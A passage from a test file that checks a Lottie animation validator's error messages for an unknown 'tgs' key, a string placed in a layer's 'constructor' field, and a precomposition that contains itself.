    expect(lottieFileProblem(withChange({ tgs: 1 }))).toBe('unknown key "tgs"');
    expect(lottieFileProblem(withChange({ layers: [{ ...shapeLayer, constructor: 'x' }] }))).toBe(
      'it has text where the player reads numbers or structure (at layers[0].constructor)',
    );
    const loop = { ty: 0, refId: 'comp_0', w: 1, h: 1, ks: {}, ip: 0, op: 30, st: 0 };
    expect(lottieFileProblem(withChange({ assets: [{ id: 'comp_0', layers: [loop] }], layers: [loop] }))).toBe(
      'assets: the precomp "comp_0" contains itself',
    );
  });
});
